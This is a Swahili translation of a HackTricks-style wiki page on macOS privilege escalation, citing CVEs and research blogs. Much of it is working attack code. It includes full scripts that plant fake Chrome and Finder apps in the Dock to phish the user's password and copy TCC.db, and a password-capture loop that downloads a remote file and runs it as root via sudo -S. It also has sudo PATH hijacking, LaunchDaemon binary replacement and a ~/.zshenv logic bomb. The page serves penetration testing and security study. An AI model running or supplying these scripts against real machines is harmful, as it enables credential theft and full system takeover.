# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>Kupandisha Privilege kwenye macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>Kupandisha Privilege ya TCC

Ikiwa ulikuja hapa kutafuta njia ya kupandisha privilege ya TCC, nenda kwenye:


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Kupandisha Privilege kwenye Linux

Mbinu nyingi za kupandisha privilege zinazoathiri Linux au mifumo mingine inayofanana na Unix pia hutumika kwenye macOS. Tazama:


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>Mwingiliano wa Mtumiaji

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Kutekwa kwa Sudo

Unaweza kupata [mbinu asili ya Kuteka Sudo ndani ya chapisho la Kupandisha Privilege kwenye Linux](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking).

Hata hivyo, macOS **huhifadhi** **`PATH`** ya mtumiaji anapotumia **`sudo`**. Hii inamaanisha kuwa njia nyingine ya kutekeleza shambulio hili ni **kuteka programu nyingine** ambazo mwathiriwa bado atatekeleza anapo **tumia sudo:**

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

Kumbuka kwamba mtumiaji anayetumia terminal huenda sana akawa **amesakinisha Homebrew**. Kwa hiyo, inawezekana kuteka programu katika **`/opt/homebrew/bin`**.

### <span class="translation-source-anchor" id="dock-impersonation"></span>Kuiga Dock

Kwa kutumia **ujanja wa kijamii** unaweza **kujifanya, kwa mfano, Google Chrome** ndani ya Kituo cha Programu na kwa hakika kutekeleza hati yako mwenyewe:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
Baadhi ya mapendekezo:

- Angalia kwenye Dock ikiwa kuna Chrome, na ikiwa ipo **iondoe** , kisha **ongeza** **ingizo bandia la Chrome** **katika nafasi ileile kwenye safu ya Dock** .

<details>
<summary>Hati ya kuiga Chrome kwenye Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
Baadhi ya mapendekezo:

- **Huwezi kuondoa Finder kwenye Dock**, kwa hiyo ukiiongeza kwenye Dock, unaweza kuweka Finder bandia karibu kabisa na ile halisi. Ili kufanya hivyo, unahitaji **kuongeza ingizo bandia la Finder mwanzoni mwa safu ya Dock**.
- Chaguo jingine ni kutoiweka kwenye Dock, bali kuifungua tu; "Finder ikiomba kudhibiti Finder" si jambo la ajabu sana.
- Chaguo jingine la **kupata ruhusa za root bila kuuliza** nenosiri kupitia kisanduku cha mazungumzo kibaya ni kufanya Finder iombe nenosiri kweli ili kutekeleza kitendo kinachohitaji ruhusa za juu:
  - Iagize Finder inakili faili mpya ya **`/etc/pam.d`** ya **`sudo`** (kidokezo cha nenosiri kitaonyesha kwamba "Finder inataka kunakili sudo")
  - Iagize Finder inakili **Programu-jalizi ya Uidhinishaji** mpya (Unaweza kudhibiti jina la faili ili kidokezo cha nenosiri kionyeshe kwamba "Finder inataka kunakili Finder.bundle")

<details>
<summary>Hati ya kuiga Finder kwenye Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>Hadaa ya kidokezo cha nenosiri + kutumia tena sudo

Programu hasidi mara nyingi hutumia mwingiliano wa mtumiaji **kunasa nenosiri linaloweza kutumiwa na sudo** na kulitumia tena kiotomatiki. Mfuatano wa kawaida:

1. Tambua mtumiaji aliyeingia kwa kutumia `whoami`.
2. **Rudia maombi ya nenosiri** hadi `dscl . -authonly "$user" "$pw"` ifanikiwe.
3. Hifadhi kitambulisho hicho kwenye akiba (kwa mfano, `/tmp/.pass`) na utekeleze vitendo vilivyoinuliwa kwa kutumia `sudo -S` (nenosiri kupitia stdin).

Mfuatano mfupi wa mfano:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

Nenosiri lililoibwa linaweza kutumiwa tena **kuondoa karantini ya Gatekeeper kwa kutumia `xattr -c`**, kunakili LaunchDaemons au faili nyingine zenye ruhusa za juu, na kuendesha hatua za ziada bila mwingiliano.<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>Kuthibitisha nenosiri lililonaswa kupitia PAM

Kidokezo cha nenosiri chenye mwonekano wa kawaida na sehemu salama ya kuingiza maandishi kinaweza kukusanya nenosiri la akaunti linalokisiwa na kulithibitisha ndani ya mchakato kupitia PAM badala ya kuzindua `dscl`, `security`, au `osascript`. Mchakato unaoita huanzisha muamala wa PAM kwa `pam_start`, hutoa nenosiri linalokisiwa kupitia callback ya mazungumzo, huita `pam_authenticate`, kisha hufunga muamala kwa `pam_end`. Ukaguzi ukishindwa, mtumiaji anaweza kurudishwa kwenye sehemu ya nenosiri; ukifaulu, nenosiri linathibitishwa bila kuanzisha mchakato tofauti wa uthibitishaji. Uthibitishaji wa PAM pekee **hau** pandishi ruhusa za mchakato unaoita wala kuidhinisha shughuli zinazohitaji ruhusa za juu.<sup>[[9]](#references)[[10]](#references)</sup>

Ikiwa nenosiri la kuingia na la Keychain linalingana, nenosiri lililonaswa linaweza pia kutumika kwa shughuli zinazohitaji nenosiri la sasa la Keychain; tazama [vikwazo vya ACL na orodha ya sehemu za Keychain](../macos-red-teaming/macos-keychain.md).<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>Njia za hivi karibuni mahususi za macOS (2023–2026)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>`AuthorizationExecuteWithPrivileges` ambayo imeacha kutumika bado inafanya kazi

`AuthorizationExecuteWithPrivileges` ilitangazwa kuwa imeacha kutumika katika toleo la 10.7 lakini **bado inafanya kazi kwenye Sonoma/Sequoia**. Vifaa vingi vya kibiashara vya kusasisha huita `/usr/libexec/security_authtrampoline` vikiwa na njia isiyoaminika. Ikiwa faili ya jozi lengwa inaweza kuandikwa na mtumiaji, unaweza kupandikiza Trojan na kutumia kidokezo halali:

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

Changanya na **mbinu za kujifanya kitu kingine zilizo hapo juu** ili kuonyesha kisanduku cha nenosiri kinachoaminika.


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>Uchunguzi wa haraka wa wasaidizi wenye ruhusa za juu / XPC

Matumizi mengi ya kisasa ya kuinua ruhusa kwenye macOS ya wahusika wengine hufuata muundo uleule: **LaunchDaemon ya root** hufichua **huduma ya Mach/XPC** kutoka **`/Library/PrivilegedHelperTools`**, kisha msaidizi **hauthibitishi mteja**, huthibitisha **akiwa amechelewa** (mbio ya PID), au hufichua **mbinu ya root** inayotumia **njia/skripti inayodhibitiwa na mtumiaji**. Hili ndilo kundi la hitilafu linalosababisha hitilafu nyingi za hivi karibuni za wasaidizi katika wateja wa VPN, vizindua michezo na visasishaji.<sup>[[2]](#references)</sup>

Orodha ya haraka ya ukaguzi wa awali:

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

Zingatia hasa wasaidizi ambao:

- huendelea kukubali maombi **baada ya kuondoa programu** kwa sababu kazi ilisalia ikiwa imepakiwa kwenye `launchd`
- hutekeleza skripti au kusoma usanidi kutoka **`/Applications/...`** au njia nyingine zinazoweza kuandikwa na watumiaji wasio wa root
- hutegemea uthibitishaji wa wenzao unaotegemea **PID** au **kitambulisho cha kifurushi pekee** , ambao unaweza kuathiriwa na mashindano ya muda

Kwa maelezo zaidi kuhusu hitilafu za uidhinishaji wa visaidizi, angalia [ukurasa huu](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md).

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>Njia za mfumo wa faili zinazopitishwa kwa ganda la root

Wakala wa ufuatiliaji wa faili wenye mapendeleo ya juu anaweza kubadilisha uundaji wa faili ya kawaida kuwa utekelezaji wa msimbo ikiwa ataumbiza njia ya `srcFile` au `trgfile` ya tukio kuwa amri na kuiendesha kwa `NSTask` kama `/bin/bash -c`. Katika matoleo ya wakala wa macOS wa Proofpoint ITM 4.4.3.148–5.0.1 yaliyoripotiwa, huduma ya root ya FAM ilifanya hivi OneDrive Known Folder Move (KFM) iliporipoti mabadiliko katika `~/Documents` au `~/Desktop` inayosimamiwa. Alama za kunukuu mbili kuzunguka njia **haziku** ilinda: Bash bado hutathmini `$(...)` na alama za nyuma za kunukuu zilizo ndani ya alama za kunukuu mbili.<sup>[[11]](#references)</sup>

Kwa jaribio lililoidhinishwa, thibitisha kuwa FAM inaendeshwa kama root na inapokea matukio kutoka kwenye saraka inayosimamiwa na OneDrive KFM. Jina la faili linalodhibitiwa lazima liwe na sintaksia ya ganda kama ilivyo, bila kuitekeleza katika ganda linalounda faili. Jina la faili haliwezi kuwa na `/`, kwa hiyo ubadilishaji unaojumuisha njia hauwezi kutumika kama jina moja la faili. Thibitisha utambulisho halisi wa huduma badala ya kuutegemea umiliki wa faili ya alama.<sup>[[11]](#references)</sup>

**Jaribio la jina la faili lisilofanya kazi:** Mfano ulio hapa chini hauundi faili iliyokusudiwa. `/` iliyo ndani ya ubadilishaji halisi huchukuliwa kama kitenganishi cha njia, wala si sehemu ya jina la faili, kwa hiyo usomaji wa mwisho hauwezi kuthibitisha utekelezaji wa root.<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

Kosa hilohilo la njia hadi ganda lilitokea pia wakati wa ukaguzi wa lebo za Microsoft Information Protection (MIP) kwenye faili za `.docx`, `.xlsx`, na `.pptx`: `OITMIPLabels.initWithFile:` iliunda amri ya ganda kwa ajili ya `/usr/bin/file`, ilhali `getXMLFromDoc:` iliunda amri ya `unzip -p` na `docProps/custom.xml`. Hii ni **kichochezi mbadala cha sindikizo hilohilo**, si mbinu tofauti ya unyonyaji; thibitisha kuwa kipengele cha uchakataji wa lebo kinashughulikia faili inayodhibitiwa kabla ya kukijaribu.<sup>[[11]](#references)</sup>

Kwa ukaguzi wa jozi, chunguza maeneo ya miito ya `NSTask setLaunchPath:` katika wakala wa ARM64 Mach-O, fuatilia matumizi ya mfuatano wa `/bin/bash`, na fuatilia hoja za `NSString stringWithFormat:` hadi kwenye njia za matukio ya mfumo wa faili au hati. Tumia `fs_usage` kuoanisha uundaji wa faili, uwasilishaji wa FileProvider, na uchakataji wa huduma. Mbinu zilizoripotiwa zilishiriki muundo wa uanzishaji wa ganda; tazama [ukaguzi wa programu za macOS](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage) kwa misingi ya ufuatiliaji.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>Urithishaji wa mazingira ya hati za PackageKit (CVE-2024-27822)

Kabla Apple haijarekebisha tatizo hili katika **Sonoma 14.5**, **Ventura 13.6.7** na **Monterey 12.7.5**, usakinishaji ulioanzishwa na mtumiaji kupitia **`Installer.app`** / **`PackageKit.framework`** ungeweza kutekeleza **hati za PKG kama root ndani ya mazingira ya mtumiaji wa sasa**. Hiyo inamaanisha kuwa kifurushi kinachotumia **`#!/bin/zsh`** kingepakia **`~/.zshenv`** ya mshambuliaji na kuiendesha kama **root** mwathiriwa alipokuwa akisakinisha kifurushi.<sup>[[3]](#references)</sup>

Hili linavutia hasa kama **bomu la kimantiki**: unahitaji tu kupata nafasi ya kuingia kwenye akaunti ya mtumiaji na faili ya kuanzisha ganda inayoweza kuandikwa, kisha unasubiri kisakinishi chochote **kinachotumia zsh** kiendeshwe na mtumiaji. Hili kwa ujumla **halihusu** usambazaji wa **MDM/Munki** kwa sababu hiyo huendeshwa ndani ya mazingira ya mtumiaji wa root.<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

Ikiwa ungependa uchambuzi wa kina zaidi wa matumizi mabaya mahususi ya visakinishi, angalia pia [ukurasa huu](macos-files-folders-and-binaries/macos-installers-abuse.md).

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>Mgongano wa lengwa la kisakinishi kupitia `.localized`

Baadhi ya visakinishi vya wahusika wengine husajili LaunchDaemon ya root ambayo faili yake inayotekelezwa inaelekezwa kwa njia isiyobadilika ndani ya `/Applications/Target.app`. Ikiwa mshambuliaji anaweza kuunda kifurushi hicho kwanza kikiwa na **kitambulisho tofauti cha kifurushi**, Installer inaweza kuhifadhi kifurushi hicho cha danganya na kuweka programu halisi katika `/Applications/Target.localized/Target.app`. Daemon bado huelekezwa kwenye njia ya awali. Kwa hiyo, faili inayotekelezwa inayodhibitiwa na mshambuliaji ndani ya kifurushi cha danganya inaweza baadaye kuendeshwa kama root.<sup>[[8]](#references)</sup>

Masharti muhimu ya awali ni:<sup>[[8]](#references)</sup>

1. Mshambuliaji anaweza kuunda au kudhibiti njia inayotarajiwa ya programu.
2. Kifurushi hakiondoi kifurushi kinachokinzana.
3. Kazi yenye upendeleo hutumia njia iliyowekwa moja kwa moja ndani ya kifurushi hicho.
4. Mtumiaji au mtiririko wa kazi wa MDM husakinisha kifurushi na kusajili kazi hiyo.

Tafuta vifurushi vilivyohamishwa, kisha kagua lengwa za LaunchDaemon kwa kutumia kitanzi cha kuorodhesha katika sehemu inayofuata:<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

Kisakinishi salama zaidi hutatua eneo la mwisho la kifurushi na kuhifadhi faili zinazotekelezwa zenye upendeleo katika eneo linalomilikiwa na root, kama vile `/Library/PrivilegedHelperTools`. Pia kinapaswa kuthibitisha umiliki na sahihi ya msimbo kabla ya kusajili au kuanzisha kazi hiyo.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>Utekaji wa lengwa la LaunchDaemon linaloweza kuandikwa

Faili ya plist ya LaunchDaemon inaweza kumilikiwa na root huku ingizo lake la `Program` au la kwanza la `ProgramArguments` likielekeza kwenye saraka inayoweza kuandikwa na mtumiaji. Kagua **njia nzima**, si ruhusa za faili inayotekelezwa pekee. Ikiwa saraka mama inaweza kuandikwa, mshambuliaji anaweza kubadilisha jina la faili inayotekelezwa inayomilikiwa na root na kuweka mbadala katika njia hiyo hiyo. Mbadala huo huendeshwa kama root wakati mwingine kazi hiyo inapoanzishwa. Kuwasha upya au kuanzisha upya huduma kwa kawaida kunatosha. Mshambuliaji hahitaji ruhusa ya kuendesha `launchctl bootstrap` katika kikoa cha mfumo.<sup>[[7]](#references)</sup>

Kwanza orodhesha kila lengo na mzazi wake wa moja kwa moja:<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

Faili au mzazi wake ukiwa na ruhusa ya kuandikika, hifadhi nakala ya mfumo asilia na ubadilishe njia hiyo kwa mzigo unaoweza kutekelezwa. Kisha subiri daemon ambayo tayari imepakiwa iwashe upya.<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>Mashindano ya viashiria vya kitambulisho vya XNU SMR (CVE-2025-24118)

Njia ya `kauth_cred_proc_update` iliyo hatarini ilisasisha `proc_ro.p_ucred` kwa kutumia API isiyo ya atomiki ya `zalloc_ro_mut` huku visomaji vya SMR vikisoma kiashiria bila kufunga. Mbinu ya umma ya kuchochea hitilafu hutumia faili bainari ya setgid iliyoandaliwa mahususi. Uzi mmoja hubadilisha kati ya vitambulisho vyake halisi na tendaji vya kikundi huku uzi mwingine ukiingia mara kwa mara kwenye mwito wa mfumo kama vile `getgid()`.<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

Ichukulie hii kama **mbinu msingi ya race condition**, si unyonyaji kamili wa kupata root. PoC iliyochapishwa inaonyesha kiashiria cha kitambulisho kilichopasuka. Kwa kawaida huishia kwenye kernel panic. Mtafiti alirudia uharibifu huo kwenye Intel pekee, na hakutoa udhibiti thabiti wa kitu cha kitambulisho kilichotokana nao. Apple ilibadilisha usasishaji huo na kubadilishana kiashiria kwa atomiki katika macOS 15.3.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>Kupita SIP kupitia Msaidizi wa Uhamishaji ("Migraine", CVE-2023-32369)

Hata kama tayari una root, SIP bado huzuia uandikaji katika maeneo ya mfumo. Hitilafu ya **Migraine** hutumia vibaya haki ya Msaidizi wa Uhamishaji `com.apple.rootless.install.heritable` kuanzisha mchakato wa mtoto unaorithi uwezo wa kupita SIP na kubatilisha njia zilizolindwa (kwa mfano, `/System/Library/LaunchDaemons`).<sup>[[5]](#references)</sup> Mnyororo huu:

1. Pata root kwenye mfumo unaotumika.
2. Chochea `systemmigrationd` kwa hali iliyoundwa mahususi ili iendeshe faili bainari inayodhibitiwa na mshambuliaji.
3. Tumia haki iliyorithiwa kurekebisha faili zinazolindwa na SIP, ili mabadiliko yabaki hata baada ya kuwasha upya.

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>Ujanja wa kupitisha usemi wa NSPredicate/XPC (aina ya hitilafu za CVE-2023-23530/23531)

Daemon nyingi za Apple hupokea vipengee vya **NSPredicate** kupitia XPC na hukagua tu sehemu ya `expressionType`, ambayo inaweza kudhibitiwa na mshambuliaji. Kwa kuunda predicate inayotathmini selectors kiholela, unaweza kupata **utekelezaji wa msimbo katika huduma za XPC za root/mfumo** (kwa mfano, `coreduetd`, `contextstored`). Ikichanganywa na njia ya awali ya kukwepa sandbox ya programu, hii hutoa **upandishaji wa haki bila maombi ya mtumiaji**. Tafuta miisho ya XPC inayosawazisha upya predicates na isiyo na visitor thabiti.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC - Upandishaji wa Haki za Root

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - kupita TCC na upandishaji wa haki kupitia mount_apfs

**Mtumiaji yeyote** (hata asiye na mapendeleo) anaweza kuunda na kuweka snapshot ya Time Machine kwa kutumia `-o noowners` na **kufikia faili ZOTE** za snapshot hiyo, akipita ukaguzi wa umiliki kwenye hifadhi ya moja kwa moja. Upendeleo pekee unaohitajika ni kwamba programu inayotumiwa (kama vile `Terminal`) iwe na **Ufikiaji Kamili wa Diski** (`kTCCServiceSystemPolicyAllfiles`).

Amri na maelezo kamili yanapatikana kwenye ukurasa wa njia za kukwepa TCC:

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>Taarifa Nyeti

Hii inaweza kusaidia kuongeza mapendeleo:


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Washirika wa Pentest - 2025, mwaka wa Infostealer](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165: Kuongezeka kwa Mapendeleo ya Ndani katika AWS Client VPN ya macOS](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822: Kuongezeka kwa Mapendeleo kupitia macOS PackageKit](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE: CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Kukwepa SIP kwa Microsoft "Migraine" (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Kituo cha Utafiti wa Hali ya Juu cha Trellix - Aina Mpya ya Hitilafu ya Kuongezeka kwa Mapendeleo kwenye macOS na iOS (CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [Kutekwa kwa LaunchDaemon: kuongezeka kwa mapendeleo na kudumisha ufikiaji kupitia ruhusa zisizo salama za folda](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [LPE kwenye macOS kupitia saraka ya .localized](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs - PamStealer: programu hasidi ya macOS inayojifanya kuwa programu ya kudhibiti ubao wa kunakili](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist - MacSync chini ya darubini](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox - Uingizaji wa amri ya root kwenye macOS kupitia FAM katika Proofpoint ITM](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
